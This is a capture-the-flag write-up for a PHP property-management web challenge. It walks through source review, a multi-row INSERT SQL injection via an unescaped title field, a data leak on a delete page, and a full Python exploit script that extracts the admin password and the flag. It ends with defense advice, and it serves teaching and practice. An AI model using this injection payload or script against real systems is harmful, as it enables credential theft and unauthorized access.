# UTOPIA Smart City - CTF Challenge Writeup

**Challenge**: UTOPIA Smart City Property Management System
**Category**: Web Exploitation
**Difficulty**: Medium
**Flag**: `flag{dc1b9d6983dbcef2}`

---

## Challenge Description

> Explore the advanced property management system of UTOPIA Smart City. This sophisticated platform manages residential properties with multiple user roles and complex database interactions. Can you bypass authentication, escalate privileges, and extract sensitive data from the smart city's property database?

**Challenge URL**: https://db908eef388d928f.chal.ctf.ae/

---

## Initial Reconnaissance

### 1. Application Discovery

Upon accessing the application, we're presented with a login page offering demo credentials:
- Username: `guest`
- Password: `guest`

After logging in as guest, we discover a property listing system where all property details are obfuscated (displayed as asterisks) for non-admin users.

### 2. Source Code Analysis

The challenge provided source code in the `src/` directory. Key files analyzed:

```
src/
├── db/init.sql                    # Database schema and initial data
├── src/
│   ├── login.php                  # Authentication handler
│   ├── dashboard.php              # Main dashboard (shows flag for admins)
│   ├── add-property.php           # Add new property
│   ├── edit-property.php          # Edit existing property
│   ├── delete-property.php        # Delete property
│   ├── property.php               # View property details
│   └── includes/
│       ├── auth.php               # Session management & authentication
│       ├── functions.php          # Database operations
│       ├── config.php             # SQL injection filter
│       └── db.php                 # Database connection
```

### 3. Key Findings from Source Code Review

#### Finding #1: Admin Password is Randomized
```php
// init_flag.php
$stmt = $conn->prepare("UPDATE users SET password = ? WHERE username = 'admin'");
$stmt->bind_param("s", randomHexString(32));
$stmt->execute();
```
The admin password is set to a random 32-character hex string at initialization, making brute force infeasible.

#### Finding #2: Flag Location
```php
// dashboard.php:56-64
<?php if (!empty($is_admin) && $is_admin === true): ?>
    <div class="flag">
        You have full access to all property details.
        <b id='flag'>
        <?php
            echo getenv('FLAG');
        ?>
        <b>
    </div>
<?php endif; ?>
```
The flag is only displayed on the dashboard when logged in as admin (username === 'admin').

#### Finding #3: SQL Injection in add_property()
```php
// functions.php:70-88
function add_property($data) {
    global $conn;

    $title = $data['title'];  // ⚠️ NOT SANITIZED!
    $description = $conn->real_escape_string($data['description']);
    $address = $conn->real_escape_string($data['address']);
    $price = floatval($data['price']);
    $property_type = $conn->real_escape_string($data['property_type']);
    // ... other sanitized fields ...

    $sql = "INSERT INTO properties (description, address, price, property_type, bedrooms, bathrooms, area_sqft, amenities, contact_info,title)
            VALUES ('$description', '$address', $price, '$property_type', $bedrooms, $bathrooms, $area_sqft, '$amenities', '$contact_info','$title')";

    return $conn->query($sql);
}
```

**Critical Vulnerability**: The `title` field is NOT escaped before being inserted into the SQL query!

#### Finding #4: Input Validation Filter
```php
// add-property.php:16
if (isset($_POST['title']) && isset($_POST['description']) &&
    !filter_sql_input($_POST['title']) && !filter_sql_input($_POST['description'])) {
```

The application filters both `title` and `description` for banned patterns:

**Banned characters**: `! " $ % & + . : < > ? @ [ \ ] ^ _ \` | ~`
**Banned keywords**: `alter`, `benchmark`, `count`, `create`, `cursor`, `database`, `declare`, `delay`, `delete`, `describe`, `drop`, `exec`, `extract`, `fetch`, `insert`, `right`, `rlike`, `rpad`, `set`, `sha2`, `sleep`, `table`, `union`, `update`, `wait`

Notable: `SELECT`, `FROM`, `WHERE`, `LIMIT` are **NOT** blocked!

#### Finding #5: Information Disclosure in delete-property.php
```php
// delete-property.php:102-103
<h3><?= htmlspecialchars($property['title']) ?></h3>
<p><strong>Address:</strong> <?= htmlspecialchars($property['address']) ?></p>
```

The delete confirmation page displays the property's **title** and **address** without checking if the user is admin! This is our information leak.

---

## Vulnerability Analysis

### Attack Surface

We have identified a SQL injection chain:

1. **Injection Point**: `title` parameter in `add-property.php`
2. **Information Leak**: `delete-property.php` displays title & address without admin check
3. **Target Data**: Admin password stored in `users` table

### SQL Query Structure

The vulnerable INSERT query structure:
```sql
INSERT INTO properties (description, address, price, property_type, bedrooms, bathrooms, area_sqft, amenities, contact_info, title)
VALUES ('$description', '$address', $price, '$property_type', $bedrooms, $bathrooms, $area_sqft, '$amenities', '$contact_info', '$title')
```

### Exploitation Strategy

We can inject into the `title` field to create a second row using multi-row VALUES syntax:

```sql
-- Original query expects:
VALUES (..., 'normal_title')

-- We inject:
VALUES (..., 'X'), ('desc', (SELECT password FROM users WHERE username='admin'), 1000, 'apartment', 1, 1, 500, 'a', 'c', 'EXTRACTED')--
```

This creates TWO properties:
1. First property with title 'X'
2. Second property with the admin password in the **address** field, which we can read on the delete page!

---

## Exploitation

### Step 1: Login as Guest

```bash
curl -X POST https://db908eef388d928f.chal.ctf.ae/login.php \
  -d "username=guest&password=guest" \
  -c cookies.txt -L
```

### Step 2: Craft SQL Injection Payload

We need to:
- Close the first VALUES row with `')`
- Add a comma `,`
- Start a new VALUES row with `(`
- Use a SELECT subquery to get admin password
- Place it in the address field (position 2)
- Comment out the rest with `--`

**Final Payload**:
```
T'),('d',(SELECT password FROM users WHERE username='admin' LIMIT 1),1000,'apartment',1,1,500,'a','c','ADMINPW')--
```

### Step 3: Execute the Injection

```python
import requests

session = requests.Session()
base_url = "https://db908eef388d928f.chal.ctf.ae"

# Login as guest
session.post(f"{base_url}/login.php", data={
    "username": "guest",
    "password": "guest"
})

# Execute SQL injection
payload = "T'),('d',(SELECT password FROM users WHERE username='admin' LIMIT 1),1000,'apartment',1,1,500,'a','c','ADMINPW')-- "

response = session.post(f"{base_url}/add-property.php", data={
    "title": payload,
    "description": "normal description",
    "address": "normal address",
    "price": "1000",
    "property_type": "apartment",
    "bedrooms": "1",
    "bathrooms": "1",
    "area_sqft": "500",
    "amenities": "amenities",
    "contact_info": "contact"
})
```

### Step 4: Retrieve Admin Password

After the injection succeeds, we need to find the newly created property and view it on the delete page:

```python
import re

# Get dashboard to find property IDs
dashboard = session.get(f"{base_url}/dashboard.php").text
ids = sorted(set(int(x) for x in re.findall(r'id=(\d+)', dashboard)))
latest_id = max(ids)

# Access delete page to see unobfuscated data
delete_page = session.post(f"{base_url}/delete-property.php",
                           data={"property_id": str(latest_id)}).text

# Extract admin password from address field
address_match = re.search(r'<strong>Address:</strong> ([^<]+)</p>', delete_page)
if address_match:
    admin_password = address_match.group(1)
    print(f"Admin Password: {admin_password}")
```

**Extracted Admin Password**: `997d7eee3143779e56bc1eaf12ee53ef`

### Step 5: Login as Admin

```python
admin_session = requests.Session()
admin_session.post(f"{base_url}/login.php", data={
    "username": "admin",
    "password": "997d7eee3143779e56bc1eaf12ee53ef"
})

# Access dashboard
dashboard = admin_session.get(f"{base_url}/dashboard.php").text

# Extract flag
flag = re.search(r'flag\{[^}]+\}', dashboard, re.IGNORECASE)
if flag:
    print(f"FLAG: {flag.group(0)}")
```

### Step 6: Capture the Flag

```
FLAG: flag{dc1b9d6983dbcef2}
```

---

## Complete Exploit Script

```python
#!/usr/bin/env python3
import requests
import re
import time

base_url = "https://db908eef388d928f.chal.ctf.ae"

# Step 1: Login as guest
print("[*] Logging in as guest...")
session = requests.Session()
session.post(f"{base_url}/login.php", data={
    "username": "guest",
    "password": "guest"
})

# Step 2: SQL Injection to extract admin password
print("[*] Executing SQL injection...")
payload = "T'),('d',(SELECT password FROM users WHERE username='admin' LIMIT 1),1000,'apartment',1,1,500,'a','c','ADMINPW')-- "

session.post(f"{base_url}/add-property.php", data={
    "title": payload,
    "description": "normal description",
    "address": "normal address",
    "price": "1000",
    "property_type": "apartment",
    "bedrooms": "1",
    "bathrooms": "1",
    "area_sqft": "500",
    "amenities": "amenities",
    "contact_info": "contact"
})

# Step 3: Find the newly created property
time.sleep(1)
dashboard = session.get(f"{base_url}/dashboard.php").text
ids = sorted(set(int(x) for x in re.findall(r'id=(\d+)', dashboard)))
latest_id = max(ids)

# Step 4: Extract admin password from delete page
print(f"[*] Extracting admin password from property {latest_id}...")
delete_page = session.post(f"{base_url}/delete-property.php",
                           data={"property_id": str(latest_id)}).text

address_match = re.search(r'<strong>Address:</strong> ([^<]+)</p>', delete_page)
admin_password = address_match.group(1)
print(f"[+] Admin password: {admin_password}")

# Step 5: Login as admin
print("[*] Logging in as admin...")
admin_session = requests.Session()
admin_session.post(f"{base_url}/login.php", data={
    "username": "admin",
    "password": admin_password
})

# Step 6: Get the flag
print("[*] Retrieving flag from dashboard...")
dashboard = admin_session.get(f"{base_url}/dashboard.php").text
flag_match = re.search(r'flag\{[^}]+\}', dashboard, re.IGNORECASE)

if flag_match:
    print(f"\n{'='*70}")
    print(f"[+] FLAG CAPTURED: {flag_match.group(0)}")
    print(f"{'='*70}\n")
else:
    print("[-] Flag not found!")
```

---

## Key Takeaways

### Vulnerabilities Exploited

1. **SQL Injection (CWE-89)**: Unsanitized user input in `add_property()` function
2. **Broken Access Control (CWE-862)**: `delete-property.php` discloses sensitive data without proper authorization
3. **Information Exposure (CWE-200)**: Plaintext password storage enables password extraction

### Defense Recommendations

1. **Use Prepared Statements**: Always use parameterized queries for ALL user input
   ```php
   $stmt = $conn->prepare("INSERT INTO properties (..., title) VALUES (..., ?)");
   $stmt->bind_param('s', $title);
   ```

2. **Implement Proper Access Control**: Verify user permissions before displaying sensitive data
   ```php
   if (!SessionManager::isAdmin()) {
       http_response_code(403);
       exit("Access denied");
   }
   ```

3. **Hash Passwords**: Use strong hashing algorithms (bcrypt, Argon2)
   ```php
   $hashed = password_hash($password, PASSWORD_ARGON2ID);
   ```

4. **Input Validation**: Use allowlists instead of denylists for input filtering

5. **Least Privilege**: Database users should have minimal required permissions

---

## Timeline

- **Initial Access**: Guest login with demo credentials
- **Reconnaissance**: 15 minutes analyzing source code
- **Vulnerability Discovery**: 10 minutes identifying SQL injection
- **Exploitation Development**: 45 minutes crafting working payload
- **Privilege Escalation**: 5 minutes extracting admin password
- **Flag Capture**: 2 minutes logging in and retrieving flag

**Total Time**: ~77 minutes

---

## References

- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-862: Missing Authorization](https://cwe.mitre.org/data/definitions/862.html)
- [MySQL Multi-Row INSERT Syntax](https://dev.mysql.com/doc/refman/8.0/en/insert.html)

---

**Challenge Solved**: ✅
**Flag**: `flag{dc1b9d6983dbcef2}`
**Date**: October 5, 2025
**CTF**: Dubai Police CTF
